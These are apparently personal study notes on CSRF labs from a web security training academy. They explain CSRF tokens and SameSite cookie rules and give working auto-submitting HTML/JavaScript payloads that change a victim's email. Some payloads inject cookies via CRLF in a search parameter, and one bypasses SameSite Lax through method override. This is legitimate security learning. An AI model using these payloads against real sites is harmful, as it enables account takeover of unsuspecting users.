<img width="1023" height="280" alt="image" src="https://github.com/user-attachments/assets/2b25edb4-5eaf-4040-8b15-b01dffc2fa57" />
<img width="1023" height="280" alt="image" src="https://github.com/user-attachments/assets/3815f6c0-ac54-42e6-9d28-94c45f5aa786" />

## Lab: CSRF vulnerability with no defenses

**payload :**
```
<form action="https://0a610074040e72ed805899bf00bd007d.web-security-academy.net/my-account/change-email" method="POST">

<input type="hidden" name="email" value="s0vndfve@gmail.com">

</form>

<script>
document.forms[0].submit();
</script>

```

this last js part will make the victim browser to execute the above http request without any action from the user like clicking any submit
button or smtg.


csrf token - verifies the authenticity of requests made by a user. Each CSRF token is unique to an individual user session and is embedded in web forms or requests.it is made by the server and shared with client application.

common way to pass the csrf token with the http request :

```
<form name="change-email-form" action="/my-account/change-email" method="POST">
    <label>Email</label>
    <input required type="email" name="email" value="example@normal-website.com">
    <input required type="hidden" name="csrf" value="50FaWgdOhi9M9wyna8taR1k3ODOR8d6u">
    <button class='button' type='submit'> Update email </button>
</form>
```

Common flaws in CSRF token implementation 

## Lab: CSRF where token validation depends on request method

Simply use the GET method instead of traditional Post method for form submission.

```
<form action="https://0a4c006803fe87098279066f000700c4.web-security-academy.net/my-account/change-email" method="GET">

<input type="hidden" name="email" value="s0vndfvdvdfefdfve@gmail.com">

</form>

<script>
document.forms[0].submit();
</script>
```

## Lab: CSRF where token validation depends on token being present

simply pass the request without any csrf, it validates CSRF token if it is only present and if it is not present it will not check for token.


## Lab: CSRF token is not tied to the user session

server checks weather the csrf token is a valid csrf but not checks weather that token belong to the user that sent the request. 

here, the attacker will first login using his creds and gets his CSRF token and attaches that in the request to the victim.

payload ::
```
<form action="https://0ac200c003c684fe80a4803200dc0096.web-security-academy.net/my-account/change-email" method="POST">

<input type="hidden" name="email" value="vein@gmail.com">
<input type="hidden" name="csrf" value="oO2dJGr6Z1f257mIB6aYyoaaBTPvlisg">

</form>


<script>
document.forms[0].submit();
</script>
```
 
## Lab: CSRF token is tied to a non-session cookie

CSRF cookie :: it is a cookie and server uses that cookie to validate the csrf token from the request it received.

<img width="977" height="205" alt="Screenshot 2026-12-03 at 18 13 45" src="https://github.com/user-attachments/assets/bd757108-56d3-4d88-bc7e-0b7020691dd9" />

in the image, the framework user two cookies one is session that validates the user and the other is csrfkey cookie. 
the vulnerability :: if the attacker can write that csrfkey cookie then this mechanism is compromised. just like prev level along with the csrf token attacker will write the csrf cookie of a valid session that he created by logging in his machine.

<img width="1023" height="180" alt="Screenshot 2026-12-03 at 18 29 25" src="https://github.com/user-attachments/assets/5768eccc-ca43-460d-b1d9-44543c42358b" />


we have search parameter that controls the set cookie function which can be used to write the cookie value.
csrfkey cookie value is changed using that parameter and the csrf token is normally passed in the html form that is making the request.

Payload ::
```
<html>
  <body>
    <form action="https://0a04005304b5334a80945d950019009c.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="anath@gmail.com">
      <input type="hidden" name="csrf" value="kVgbNtgEUP7RHRZ8EIOQ4071oPLFwd5q">
    </form>
    <img
      src="https://0a04005304b5334a80945d950019009c.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrfKey=smp4Xg9TpEA631Jhki1S2eF5rikvOerL%3b%20SameSite=None"
      onerror="document.forms[0].submit()">
  </body>
</html>
```


## Lab: CSRF token is simply duplicated in a cookie


csrf in cookie and csrf token will be same. instead of having two different values in cookie n token it will keep both same and compare
them at the server.

the attacker need to keep both same. in this particular it is not even checking weather that csrf is a valid one or not it is directly
checking weather both are same.

```
<html>
  <body>
    <form action="https://0a0d00e4043092fd80ca35b50065008b.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="dvfefdvefath@gmail.com">
      <input type="hidden" name="csrf" value="p9QyNw9CFsSMyhpg2V5PLQ4JkdiNROTd">
    </form>
    <img
      src="https://0a0d00e4043092fd80ca35b50065008b.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrf=p9QyNw9CFsSMyhpg2V5PLQ4JkdiNROTd%3b%20SameSite=None"
      onerror="document.forms[0].submit()">
  </body>
</html>
```

## SAME SITE

It is a mechanism used by browser to check weather the cookie sent is sent through other sites cookie or same site's cookie.the cookie is
set by the server.

difference between **``origin``** and **``site``**

site can have different domains like subdomains but they still called as same site websites. But the origin is completely a unique one to identify a particular site. 
Two URLs are considered to have the same origin if they share the exact same scheme, domain name, and port.

<img width="824" height="518" alt="Screenshot 2026-12-07 at 17 45 11" src="https://github.com/user-attachments/assets/d80ab674-1ca0-48be-8a74-1f47db29ce26" />

<img width="596" height="685" alt="Screenshot 2026-12-07 at 17 57 42" src="https://github.com/user-attachments/assets/3e7c84f7-1a82-4132-a272-115ce2e426b7" />

```
Set-Cookie: session=0F8tgdOhi9ynR1M9wa3ODa; SameSite=Strict
```
**```Strict```** - it is a samesite value attribute value which tells the browser to send the request to the domain request only if it is from same site. no cross site requests are made by the browser.

**```Lax```** 
Lax is a spl type of restrictions which allows cross origin requests only for some extent.
- The request uses the GET method.
- The request resulted from a top-level navigation by the user, such as clicking on a link.

**```None```** 
attribute value which will allow all requests from any origin triggered by any origin triggered by any means like iframe or any js script.

if samesite=None then secure attribute is must to send the data encrypted over https.


**Bypassing SameSite Lax restrictions using GET requests**

we can make the browser to read the request method as **GET** and make the server read it as **POST** which helps attacker to submit forms.

## Lab: SameSite Lax bypass via method override

```
<html>
  <body>
    <form action="https://0ad900630352163280788afb00f8009e.web-security-academy.net/my-account/change-email" method="GET">
      <input type="hidden" name="_method" value="POST">
      <input type="hidden" name="email" value="dvfefvrffdvefath@gmail.com">
    </form>
      <script>
         document.forms[0].submit();
      </script>
  </body>
</html>
```

